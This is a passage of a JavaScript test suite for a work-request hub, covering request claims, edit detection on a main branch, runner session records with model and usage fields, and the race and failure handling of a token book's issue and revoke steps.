  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  let open; mains.demo.gate = new Promise((r) => { open = r }); mains.demo.once = true
  const stale = h.call('POST', '/projects/demo/requests', a, { row: 'R5' }) // its read began on main A
  await new Promise((r) => setTimeout(r, 50))
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  open()
  const s = await stale
  assert.equal(s.status, 409)
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(typeof r.editedOnMain, 'string')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).status, 409)
  assert.equal((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.updates.filter((u) => /edited on main/.test(u.words)).length, 1)
  assert.ok(mains.demo.sawRead.some((o) => o && o.waitFetchMs > 0)) // the clearing asked for a fresh read
})

test(`${kind}: S1e final check 2 (pR): a row edited back is read afresh before any 409 — a hub read behind main does not keep the mark`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  mains.demo.staleText = READY_MD('**B**'); mains.demo.readyText = READY_MD() // main has it back; the hub's last fetch has not
  const back = await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  assert.equal(back.status, 200); assert.equal(back.body.did, 'unedited'); assert.equal(back.body.request.editedOnMain, null)
})

test(`${kind}: S1e final check 2: a row check never clears a mark set while it read main`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a) // started
  let open; mains.demo.gate = new Promise((r) => { open = r }); mains.demo.once = true
  const rc = h.call('POST', '/projects/demo/requests/1/row-check', a) // its read began on the old words
  await new Promise((r) => setTimeout(r, 50))
  mains.demo.readyText = READY_MD('**B**')
  assert.equal((await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })).body.did, 'noted')
  open(); await rc
  assert.equal(typeof (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.editedOnMain, 'string')
})

test(`${kind}: S1e final check: a row check that finds the edit answers the request as it now is`, async (t) => {
  const mains = { demo: { readyText: READY_MD(), questions: [] } }
  const h = await hub({ mains }); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', a, { row: 'R5' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', a)
  await h.call('POST', '/projects/demo/requests/1/row-check', a)
  await h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'blocked', words: 'red', stop: { for: 'runner', why: 'other' } })
  await h.call('POST', '/projects/demo/requests/1/refile', OWNER, { words: 'again' })
  await h.call('POST', '/projects/demo/requests/1/claim', a)
  mains.demo.readyText = READY_MD('**The runner, edited**')
  const rc = await h.call('POST', '/projects/demo/requests/1/row-check', a)
  assert.equal(rc.body.go, true); assert.equal(rc.body.noted, true); assert.equal(typeof rc.body.request.editedOnMain, 'string')
})

test(`${kind}: A4: the runner holding a request notes each of its sessions on it — the model, the tokens, the exit code`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const other = (await h.book.issue({ name: 'r2', role: 'runner', machine: 'laptop' })).token
  const sam = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'first' })
  const claim = await h.call('POST', '/projects/demo/requests/1/claim', runner)
  const start = { key: '0123456789abcdef', model: 'opus', modelFrom: 'runner.json model', kind: 'build', startedAt: '2026-12-12T10:00:00.000Z' }
  const a = await h.call('POST', '/projects/demo/requests/1/session', runner, start)
  assert.equal(a.status, 200); assert.deepEqual(a.body.request.sessions, [start])
  assert.equal(a.body.request.state, 'working') // a note, never a move
  const end = { key: '0123456789abcdef', model: 'claude-opus-5-5', endedAt: '2026-12-12T11:00:00.000Z', exitCode: 0, tokens: { input: 10, output: 20, cacheRead: 30, cacheWrite: 40 }, costUsd: 1.25, turns: 7 }
  const b = await h.call('POST', '/projects/demo/requests/1/session', runner, end)
  assert.deepEqual(b.body.request.sessions, [{ ...start, ...end }]) // the same session: merged
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { ...start, key: 'fedcba9876543210' })).body.request.sessions.length, 2)
  // only the runner that holds it; never a filer or the session itself
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', other, start)).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', sam, start)).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', claim.body.sessionToken, start)).status, 403)
  // what is noted is checked
  for (const bad of [{}, { ...start, key: 'x' }, { ...start, model: 'a b' }, { ...end, tokens: { input: -1, output: 0, cacheRead: 0, cacheWrite: 0 } }, { ...end, tokens: { input: 1 } }, { ...end, exitCode: 1.5 }, { ...end, costUsd: 'lots' }, { ...start, startedAt: 'yesterday' }, { ...start, extra: 1 }])
    assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, bad)).status, 400, JSON.stringify(bad))
  // kept to the last twenty
  for (let i = 0; i < 25; i++) await h.call('POST', '/projects/demo/requests/1/session', runner, { key: `${String(i).padStart(2, '0')}23456789abcdef`, model: null, startedAt: '2026-12-12T12:00:00.000Z' })
  const s = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.sessions
  assert.equal(s.length, 20); assert.equal(s.at(-1).key, '2423456789abcdef')
})

test(`${kind}: DECISIONS 99: filing may name a kind and a model; a bad one is refused (400) and nothing is filed`, async (t) => {
  const h = await hub(); t.after(h.close)
  const sam = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const a = await h.call('POST', '/projects/demo/requests', sam, { words: 'review the login', kind: 'check' })
  assert.equal(a.status, 201); assert.equal(a.body.request.kind, 'check'); assert.equal(a.body.request.model, undefined)
  const b = await h.call('POST', '/projects/demo/requests', OWNER, { words: 'tidy the readme', kind: 'text', model: 'claude-fable-5-2' })
  assert.equal(b.status, 201); assert.equal(b.body.request.kind, 'text'); assert.equal(b.body.request.model, 'claude-fable-5-2')
  for (const bad of [{ kind: 'deploy' }, { kind: 'BUILD' }, { model: 'two words' }, { model: 5 }])
    assert.equal((await h.call('POST', '/projects/demo/requests', sam, { words: 'x', ...bad })).status, 400, JSON.stringify(bad))
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).body.requests.length, 2)
})

test(`${kind}: DECISIONS 88: a session's end carries its subscription usage beside costUsd, readable on GET; bad shapes refused`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'first' })
  await h.call('POST', '/projects/demo/requests/1/claim', runner)
  const usage = { account: 'Account 1', fiveHourPts: 12, weekPts: 10, dollars: 0.92 }
  const end = { key: '0123456789abcdef', endedAt: '2026-12-12T11:00:00.000Z', exitCode: 0, costUsd: 1.25, usage }
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, end)).status, 200)
  const said = { account: 'Account 1 → Account 2', fiveHourPts: null, weekPts: null, dollars: null, note: 'unknown: the account switched during the job' }
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: 'fedcba9876543210', usage: said })).status, 200)
  const s = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request.sessions
  assert.deepEqual(s.map((x) => x.usage), [usage, said])
  assert.equal(s[0].costUsd, 1.25) // kept: the API-equivalent
  for (const bad of [{ ...usage, weekPts: -1 }, { ...usage, dollars: 'lots' }, { ...usage, extra: 1 }, { ...usage, account: 'a\nb' }, { ...usage, note: 'x'.repeat(301) }, { ...usage, fiveHourPts: '1' }, 'usage', null, { fiveHourPts: 1 },
    // review 1 of #23: an account is "Account <n>", never an email or its local part (filers and proposers read it)
    { ...usage, account: 'pat@example.com' }, { ...usage, account: 'pat.lee' }, { ...usage, account: 'work' }, { ...usage, account: 'Account 1 → pat@example.com' }, { ...usage, account: 'Account x' }])
    assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: '0123456789abcdef', usage: bad })).status, 400, JSON.stringify(bad))
})

test(`${kind}: review: any provider's model name is noted (Vertex's @, Bedrock's ids); a control character is not`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'first' })
  await h.call('POST', '/projects/demo/requests/1/claim', runner)
  for (const model of ['claude-sonnet-4-5@20250929', 'us.anthropic.claude-opus-4-1-20250805-v1:0', 'arn:aws:bedrock:us-east-1:123456789012:inference-profile/x', 'opus[1m]'])
    assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: '0123456789abcdef', model, fallbackFrom: model })).status, 200, model)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: '0123456789abcdef', model: 'a\nb' })).status, 400)
})

test(`${kind}: A6: a runner's notice reaches the owner through the hub (no GitHub sign-in works; its state file unread); only a runner sends one`, async (t) => {
  const heard = []
  const h = await hub({ notice: (n) => { heard.push(n); return { seq: 1 } } }); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const sam = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const r = await h.call('POST', '/projects/demo/runner/notice', runner, { speak: 'The runner on bench has no GitHub sign-in.', text: 'No GitHub sign-in works: …' })
  assert.equal(r.status, 200)
  assert.deepEqual(heard, [{ speak: 'The runner on bench has no GitHub sign-in.', text: 'The runner on bench, demo: No GitHub sign-in works: …', from: 'runner' }])
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', sam, { speak: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', OWNER, { speak: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', runner, {})).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', runner, { speak: 'x'.repeat(301) })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', runner, { speak: 'x', text: 'y'.repeat(4001) })).status, 400)
  const none = await hub(); t.after(none.close) // a hub with no voice piece: said, never lost silently
  const r2 = (await none.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const n = await none.call('POST', '/projects/demo/runner/notice', r2, { speak: 'x' })
  assert.equal(n.status, 501); assert.match(n.body.error, /no way to tell the owner/)
})
}

// ---- S1f review 1 (2026-12-10) ----
// a hub whose token book lets another hub act while this one awaits a liveness check (a database round trip)
async function raceHub() {
  const { openStorage } = await import('../src/storage/index.mjs')
  const storage = await openStorage({ kind: 'memory' })
  const book = new TokenBook({ storage })
  const store = new RequestStore({ storage, project: 'demo' })
  const secret = hubSecret(join(mkdtempSync(join(DIR, 'race-')), 'secret'))
  const race = { then: null, afterCheck: null }
  const slowBook = { check: async (t) => { const r = await book.check(t); if (race.afterCheck) { const f = race.afterCheck; race.afterCheck = null; await f() } return r }, live: async (id) => { const r = await book.live(id); if (race.then) { const f = race.then; race.then = null; await f() } return r } }
  const logged = []
  const handle = createRequestsApi({ book: slowBook, storeFor: (p) => (p === 'demo' ? store : null), owner: { token: OWNER, name: 'Owner' }, secret, log: (m) => logged.push(m) })
  const server = createServer(async (q, s) => { await handle(q, s, new URL(q.url, 'http://x')) })
  await new Promise((r) => server.listen(0, '127.0.0.1', r))
  const base = `http://127.0.0.1:${server.address().port}`
  const call = async (m, p, tok, body) => { const r = await fetch(base + p, { method: m, headers: { authorization: `Bearer ${tok}`, 'content-type': 'application/json' }, body: body && JSON.stringify(body) }); return { status: r.status, body: await r.json() } }
  return { book, store, race, call, logged, close: () => { server.close(); storage.close() } }
}

test('review 1 (S1f): a session whose claim ends while its report is in flight does not write onto the next claim', async (t) => {
  const h = await raceHub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'bench', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'build x' })
  const c1 = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  h.race.then = async () => { // the runner hands it back and claims it again meanwhile: claim 2
    await h.store.report(1, { state: 'blocked', words: 'session ended early', stop: { for: 'runner', why: 'ended' } })
    await h.store.refile(1, { words: 'built again fresh' })
    await h.store.claim(1, { machine: 'bench', by: c1.request.claim.by })
  }
  const r = await h.call('POST', '/projects/demo/requests/1/report', c1.sessionToken, { state: 'ready', words: 'old session says done', commit: 'abcdef1' })
  assert.equal(r.status, 401)
  const now = await h.store.get(1)
  assert.equal(now.claim.k, 2); assert.equal(now.state, 'working'); assert.doesNotMatch(now.updates.at(-1).words, /old session/)
})

test('review 1 (S1f): a runner that passed the "not held" check does not write onto a claim another runner took meanwhile', async (t) => {
  const h = await raceHub(); t.after(h.close)
  const gone = (await h.book.issue({ name: 'old bench', role: 'runner', machine: 'bench' }))
  const laptop = (await h.book.issue({ name: 'laptop', role: 'runner', machine: 'laptop' })).token
  const bench2 = (await h.book.issue({ name: 'bench2', role: 'runner', machine: 'bench' })).entry
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'build x' })
  await h.call('POST', '/projects/demo/requests/1/claim', gone.token)
  await h.call('POST', '/projects/demo/requests/1/report', gone.token, { state: 'blocked', words: 'stuck', stop: { for: 'runner', why: 'ended' } })
  await h.book.revoke(gone.entry.id) // its runner withdrawn: anyone's to clear
  h.race.then = async () => { // meanwhile the bench's new runner refiles and claims it
    await h.store.refile(1, { words: 'again' })
    await h.store.claim(1, { machine: 'bench', by: bench2.id })
  }
  const r = await h.call('POST', '/projects/demo/requests/1/report', laptop, { state: 'blocked', words: 'laptop says stuck', stop: { for: 'runner', why: 'ended' } })
  assert.equal(r.status, 403)
  const now = await h.store.get(1)
  assert.equal(now.state, 'working'); assert.equal(now.claim.by, bench2.id)
})

test('review 1 (S1f): a storage that cannot serve answers a plain 503 — its own words (a path, a host) only in the log', async (t) => {
  const dir = mkdtempSync(join(DIR, 'leak-'))
  const tokensFile = join(dir, 'tokens.json'); writeFileSync(tokensFile, '{"version":1,"tokens":[{"id":"zz"}]}')
  const { openStorage } = await import('../src/storage/index.mjs')
  const storage = async () => { const s = await openStorage({ kind: 'memory' }); await importTokens({ storage: s, file: tokensFile }); return s }
  const logged = []
  const handle = createRequestsApi({
    book: new TokenBook({ storage }), owner: { token: OWNER, name: 'O' }, secret: hubSecret(join(dir, 'secret')), log: (m) => logged.push(m),
    storeFor: () => { throw new RequestError('broken', 'The database at db.internal:27017 failed') },
  })
  const server = createServer(async (q, s) => { await handle(q, s, new URL(q.url, 'http://x')) })
  await new Promise((r) => server.listen(0, '127.0.0.1', r)); t.after(() => server.close())
  const base = `http://127.0.0.1:${server.address().port}`
  const a = await fetch(`${base}/projects/demo/requests`, { headers: { authorization: `Bearer gw_000000000000_${'a'.repeat(32)}` } })
  assert.equal(a.status, 503)
  const said = await a.text()
  assert.doesNotMatch(said, /tokens\.json|\/tmp|entry 0/); assert.match(said, /storage cannot serve/)
  const b = await fetch(`${base}/projects/demo/requests`, { headers: { authorization: `Bearer ${OWNER}` } })
  assert.equal(b.status, 503); assert.doesNotMatch(await b.text(), /db\.internal|27017/)
  assert.ok(logged.some((m) => /tokens\.json/.test(m)) && logged.some((m) => /db\.internal/.test(m)), logged.join('\n'))
})

for (const [kind, openKind] of storageKinds(DIR)) {
  test(`${kind}: review 1 (S1f): two hubs issuing one name with their clocks apart still leave one live token, withdrawn by name`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const B = new TokenBook({ storage: real, now: () => new Date(Date.now() + 120_000) }) // two minutes ahead
    let fired = false
    const viewA = { collection: (n) => real.collection(n), next: async (n) => { if (!fired) { fired = true; await B.issue({ name: 'deploy bot', role: 'filer' }).catch(() => {}) } return real.next(n) } }
    const A = new TokenBook({ storage: viewA })
    await A.issue({ name: 'deploy bot', role: 'filer' }).catch(() => {})
    const live = (await A.list()).filter((x) => !x.revokedAt && x.name === 'deploy bot')
    assert.equal(live.length, 1, JSON.stringify(live))
    await A.revoke('deploy bot')
    assert.deepEqual((await A.list()).filter((x) => !x.revokedAt), [])
  })

  test(`${kind}: review 1 (S1f): withdrawing by name finds a live token whose reservation is gone; several live are named by id`, async (t) => {
    const storage = await openKind(); t.after(() => storage.close({ drop: true }))
    const book = new TokenBook({ storage })
    const a = (await book.issue({ name: 'Sam', role: 'filer' })).entry
    const names = storage.collection('token_names')
    const r = (await names.find({}))[0]; await names.remove(r.id, r.v)
    assert.equal((await book.revoke('sam')).id, a.id)
    // two live with one name (a database restored by hand): the name alone is not enough
    const tokens = storage.collection('tokens')
    for (const id of ['aaaaaaaaaaaa', 'bbbbbbbbbbbb']) await tokens.insert({ id, n: 90, name: 'Kim', role: 'filer', machine: null, projects: ['*'], hash: '0'.repeat(64), createdAt: '2026-12-10T10:00:00.000Z', revokedAt: null })
    await assert.rejects(book.revoke('Kim'), /aaaaaaaaaaaa.*bbbbbbbbbbbb|bbbbbbbbbbbb.*aaaaaaaaaaaa/)
    assert.equal((await book.revoke('aaaaaaaaaaaa')).id, 'aaaaaaaaaaaa')
  })

  test(`${kind}: review 1 (S1f): an insert that failed after it wrote still gives its token`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const flaky = { next: (n) => real.next(n), collection: (n) => { const c = real.collection(n); return n !== 'tokens' ? c : { ...c, insert: async (d) => { await c.insert(d); throw new StorageError('down', 'the answer was lost') } } } }
    const book = new TokenBook({ storage: flaky })
    const { token } = await book.issue({ name: 'Sam', role: 'filer' })
    assert.equal((await book.check(token)).name, 'Sam')
  })

  test(`${kind}: review 1 (S1f): the import takes over a name's reservation left behind, never passes it over`, async (t) => {
    const storage = await openKind(); t.after(() => storage.close({ drop: true }))
    const dir = mkdtempSync(join(DIR, 'imp-')), file = join(dir, 'tokens.json')
    writeFileSync(file, JSON.stringify({ version: 1, tokens: [{ id: 'aaaaaaaaaaaa', name: 'Sam', role: 'filer', machine: null, projects: ['*'], hash: '0'.repeat(64), createdAt: '2026-12-09T10:00:00.000Z', revokedAt: null }] }))
    await storage.collection('token_names').insert({ id: 'name_73616d', token: 'cccccccccccc', at: '2026-12-09T10:00:00.000Z' }) // a token never stored
    assert.deepEqual(await importTokens({ storage, file }), { imported: 1 })
    assert.equal((await storage.collection('token_names').get('name_73616d')).token, 'aaaaaaaaaaaa')
    const book = new TokenBook({ storage })
    await assert.rejects(book.issue({ name: 'sam', role: 'filer' }), /already/)
    assert.equal((await book.revoke('Sam')).id, 'aaaaaaaaaaaa')
  })
}

// ---- S1f review 2 (2026-12-10) ----
for (const [kind, openKind] of storageKinds(DIR)) {
  const live = async (book, name) => (await book.list()).filter((x) => !x.revokedAt && x.name.toLowerCase() === name.toLowerCase())

  test(`${kind}: review 2 (S1f): a hub taking over a reservation left behind never deletes the one another hub made meanwhile`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const B = new TokenBook({ storage: real })
    const old = await B.issue({ name: 'x', role: 'filer' })
    const { mutate } = await import('../src/storage/index.mjs')
    await mutate(real.collection('tokens'), old.entry.id, (x) => ({ ...x, revokedAt: new Date().toISOString() })) // a withdraw cut off before it freed the name
    let fired = false
    const meanwhile = async () => { if (!fired) { fired = true; await B.issue({ name: 'x', role: 'filer' }) } }
    const wrap = (c) => ({ ...c, remove: async (...a) => { await meanwhile(); return c.remove(...a) }, update: async (...a) => { await meanwhile(); return c.update(...a) } })
    const A = new TokenBook({ storage: { collection: (n) => (n === 'token_names' ? wrap(real.collection(n)) : real.collection(n)), next: (n) => real.next(n) } })
    await A.issue({ name: 'x', role: 'filer' }).catch(() => {})
    assert.equal(fired, true)
    assert.equal((await live(B, 'x')).length, 1)
  })

  test(`${kind}: review 2 (S1f): a withdrawal freeing its name never frees the reservation another hub took meanwhile`, async (t) => {
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const B = new TokenBook({ storage: real })
    await B.issue({ name: 'x', role: 'filer' })
    let gets = 0, fired = false
    const wrap = (c) => ({ ...c, get: async (id) => { gets++; const r = await c.get(id); if (gets === 2 && !fired) { fired = true; await B.issue({ name: 'x', role: 'filer' }).catch(() => {}) } return r } })
    const A = new TokenBook({ storage: { collection: (n) => (n === 'token_names' ? wrap(real.collection(n)) : real.collection(n)), next: (n) => real.next(n) } })
    await A.revoke('x')
    await B.issue({ name: 'x', role: 'filer' }).catch(() => {})
    assert.ok((await live(B, 'x')).length <= 1)
  })

  test(`${kind}: review 2 (S1f): step 3 failing leaves no live token nobody was shown; its write landing with its answer lost gives the token`, async (t) => {
    const { StorageError } = await import('../src/storage/index.mjs')
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    for (const landed of [false, true]) {
      let once = true
      const wrap = (c) => ({ ...c, update: async (...a) => { if (once) { once = false; if (landed) await c.update(...a); throw new StorageError('down', 'connection reset') } return c.update(...a) } })
      const A = new TokenBook({ storage: { collection: (n) => (n === 'token_names' ? wrap(real.collection(n)) : real.collection(n)), next: (n) => real.next(n) } })
      const name = landed ? 'landed' : 'lost'
      const out = await A.issue({ name, role: 'filer' }).catch((e) => e)
      if (landed) { assert.equal((await A.check(out.token)).name, name); continue }
      assert.ok(out instanceof Error)
      assert.deepEqual(await live(A, name), [])
      assert.equal((await A.issue({ name, role: 'filer' })).entry.name, name) // the name is free again
    }
  })

  test(`${kind}: review 2 (S1f): an old unmarked reservation whose token is live is taken over, that token withdrawn`, async (t) => {
    const storage = await openKind(); t.after(() => storage.close({ drop: true }))
    let now = Date.UTC(2026, 11, 10, 12)
    const book = new TokenBook({ storage, now: () => new Date(now) })
    const tokens = storage.collection('tokens'), names = storage.collection('token_names')
    // a hub stopped between storing its token and marking the name: a live token nobody was shown
    await tokens.insert({ id: 'aaaaaaaaaaaa', n: 1, name: 'bot', role: 'filer', machine: null, projects: ['*'], hash: '0'.repeat(64), createdAt: new Date(now).toISOString(), revokedAt: null })
    await names.insert({ id: 'name_626f74', token: 'aaaaaaaaaaaa', at: new Date(now).toISOString(), stored: false })
    await assert.rejects(book.issue({ name: 'bot', role: 'filer' }), /already/) // in flight still
    now += 61_000
    assert.equal((await book.issue({ name: 'bot', role: 'filer' })).entry.name, 'bot')
    assert.ok((await tokens.get('aaaaaaaaaaaa')).revokedAt)
    assert.equal((await live(book, 'bot')).length, 1)
  })

  test(`${kind}: review 2 (S1f): a name freed is kept, free (its version only rises); issued again after`, async (t) => {
    const storage = await openKind(); t.after(() => storage.close({ drop: true }))
    const book = new TokenBook({ storage })
    await book.issue({ name: 'Sam', role: 'filer' })
    const v1 = (await storage.collection('token_names').get('name_73616d')).v
    await book.revoke('Sam')
    const freed = await storage.collection('token_names').get('name_73616d')
    assert.equal(freed.token, null); assert.ok(freed.v > v1)
    await book.issue({ name: 'sam', role: 'filer' })
    assert.ok((await storage.collection('token_names').get('name_73616d')).v > freed.v)
  })

  test(`${kind}: review 2 (S1f): a refused issue whose own withdrawal fails says so in the log`, async (t) => {
    const { StorageError } = await import('../src/storage/index.mjs')
    const real = await openKind(); t.after(() => real.close({ drop: true }))
    const logged = []
    let taken = false
    const names = (c) => ({ ...c, update: async (id, v, d) => { if (d.stored && !taken) { taken = true; return null } return c.update(id, v, d) } }) // another hub took it
    const tokens = (c) => ({ ...c, update: async () => { throw new StorageError('down', 'connection reset') } })
    const A = new TokenBook({ storage: { collection: (n) => (n === 'token_names' ? names(real.collection(n)) : n === 'tokens' ? tokens(real.collection(n)) : real.collection(n)), next: (n) => real.next(n) }, log: (m) => logged.push(m) })
    await assert.rejects(A.issue({ name: 'bot', role: 'filer' }), /already/)
    assert.ok(logged.some((m) => /withdraw/i.test(m) && /connection reset/.test(m)), logged.join('\n'))
  })
}

test('review 2 (S1f): a claim re-checks inside the compare-and-set that its runner token is still live', async (t) => {
  const h = await raceHub(); t.after(h.close)
  const r = await h.book.issue({ name: 'bench', role: 'runner', machine: 'bench' })
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'build x' })
  h.race.afterCheck = async () => { await h.book.revoke(r.entry.id) } // withdrawn after its token was checked, before the claim writes
  const out = await h.call('POST', '/projects/demo/requests/1/claim', r.token)
  assert.equal(out.status, 401)
  assert.equal((await h.store.get(1)).state, 'filed')
})

test('review 2 (S1f): the hub\'s own settings failing (storeFor) are a plain 503, never a 400 with their words', async (t) => {
  const { StorageError } = await import('../src/storage/index.mjs')
  const dir = mkdtempSync(join(DIR, 'cfg-'))
  const { openStorage } = await import('../src/storage/index.mjs')
  const storage = await openStorage({ kind: 'memory' })
  const handle = createRequestsApi({ book: new TokenBook({ storage }), owner: { token: OWNER, name: 'O' }, secret: hubSecret(join(dir, 'secret')), log: () => {},
    storeFor: () => { throw new StorageError('invalid', 'GOBLIN_STORE=memory is for tests only') }, boardFor: () => { throw Object.assign(new Error('bad /home/someone/x'), { code: 'invalid' }) } })
  const server = createServer(async (q, s) => { await handle(q, s, new URL(q.url, 'http://x')) })
  await new Promise((r) => server.listen(0, '127.0.0.1', r)); t.after(() => server.close())
  for (const p of ['requests', 'questions']) {
    const r = await fetch(`http://127.0.0.1:${server.address().port}/projects/demo/${p}`, { headers: { authorization: `Bearer ${OWNER}` } })
    assert.equal(r.status, 503, p); assert.doesNotMatch(await r.text(), /GOBLIN_STORE|\/home/)
  }
})

test('review 2 (S1f): a skipped import\'s note is in the owner\'s request list; the token book keeps its own', async (t) => {
  const { openStorage } = await import('../src/storage/index.mjs')
  const { importRequests } = await import('../src/store.mjs')
  const storage = await openStorage({ kind: 'memory' }); t.after(() => storage.close())
  const dir = mkdtempSync(join(DIR, 'note-'))
  const store = new RequestStore({ storage, project: 'demo' })
  await store.file({ words: 'its own', byName: 'a' })
  const at = '2026-12-09T10:00:00.000Z'
  writeFileSync(join(dir, 'requests.json'), JSON.stringify({ version: 1, next: 2, requests: [{ id: 'req_0000000000ff', n: 1, byName: 'o', words: 'old', via: null, state: 'filed', updates: [], commit: null, stop: null, shipBy: null, shipAt: null, withdrawnBy: null, createdAt: at, updatedAt: at }] }))
  assert.ok((await importRequests({ storage, project: 'demo', file: join(dir, 'requests.json') })).skipped)
  const book = new TokenBook({ storage })
  const filer = (await book.issue({ name: 'Sam', role: 'filer' })).token
  const handle = createRequestsApi({ book, storeFor: () => store, owner: { token: OWNER, name: 'O' }, secret: hubSecret(join(dir, 'secret')) })
  const server = createServer(async (q, s) => { await handle(q, s, new URL(q.url, 'http://x')) })
  await new Promise((r) => server.listen(0, '127.0.0.1', r)); t.after(() => server.close())
  const get = (tok) => fetch(`http://127.0.0.1:${server.address().port}/projects/demo/requests`, { headers: { authorization: `Bearer ${tok}` } }).then((r) => r.json())
  assert.match((await get(OWNER)).note, /not imported/)
  assert.equal((await get(filer)).note, undefined)
  // the token file: skipped beside another book's tokens, kept as the book's note until an import succeeds
  writeFileSync(join(dir, 'tokens.json'), JSON.stringify({ version: 1, tokens: [{ id: 'aaaaaaaaaaaa', name: 'Sam', role: 'filer', machine: null, projects: ['*'], hash: '0'.repeat(64), createdAt: at, revokedAt: null }] }))
  assert.ok((await importTokens({ storage, file: join(dir, 'tokens.json') })).skipped)
  assert.match(await book.importNote(), /not imported/)
})

test('review 2 (S1f): a storage error escaping a read is a 503, never a 400 with its words', async (t) => {
  const h = await raceHub(); t.after(h.close)
  const { StorageError } = await import('../src/storage/index.mjs')
  const r = await h.book.issue({ name: 'bench', role: 'runner', machine: 'bench' })
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x' })
  const c = (await h.call('POST', '/projects/demo/requests/1/claim', r.token)).body
  h.race.then = async () => { throw new StorageError('invalid', 'a key at /home/someone') }
  const out = await h.call('GET', '/projects/demo/requests/1', c.sessionToken)
  assert.equal(out.status, 503); assert.doesNotMatch(JSON.stringify(out.body), /home/)
})

// ---- S1f review 3 (2026-12-10) ----
// a view of a storage whose collection calls can be hooked: hooks[`${collection}.${op}`] = async (args, run) => result
const hooked = (real, hooks = {}) => ({
  next: (n) => real.next(n),
  collection: (name, o) => {
    const c = real.collection(name, o)
    return Object.fromEntries(['get', 'insert', 'update', 'remove', 'find'].map((op) => [op, (...args) => (hooks[`${name}.${op}`] ? hooks[`${name}.${op}`](args, () => c[op](...args)) : c[op](...args))]))
  },
})
const liveCalled = async (storage, name) => (await storage.collection('tokens').find({})).filter((x) => !x.revokedAt && x.name.toLowerCase() === name.toLowerCase())
const oldToken = (id, name = 'ci') => { const token = `gw_${id}_${'B'.repeat(32)}`; return { token, entry: { id, name, role: 'filer', machine: null, projects: ['*'], hash: createHash('sha256').update(token).digest('hex'), createdAt: '2026-12-01T00:00:00.000Z', revokedAt: null } } }

for (const [kind, openKind] of storageKinds(DIR)) {
  test(`${kind}: review 3 (S1f): a slow hub taken over between its steps never shows a withdrawn token`, async (t) => {
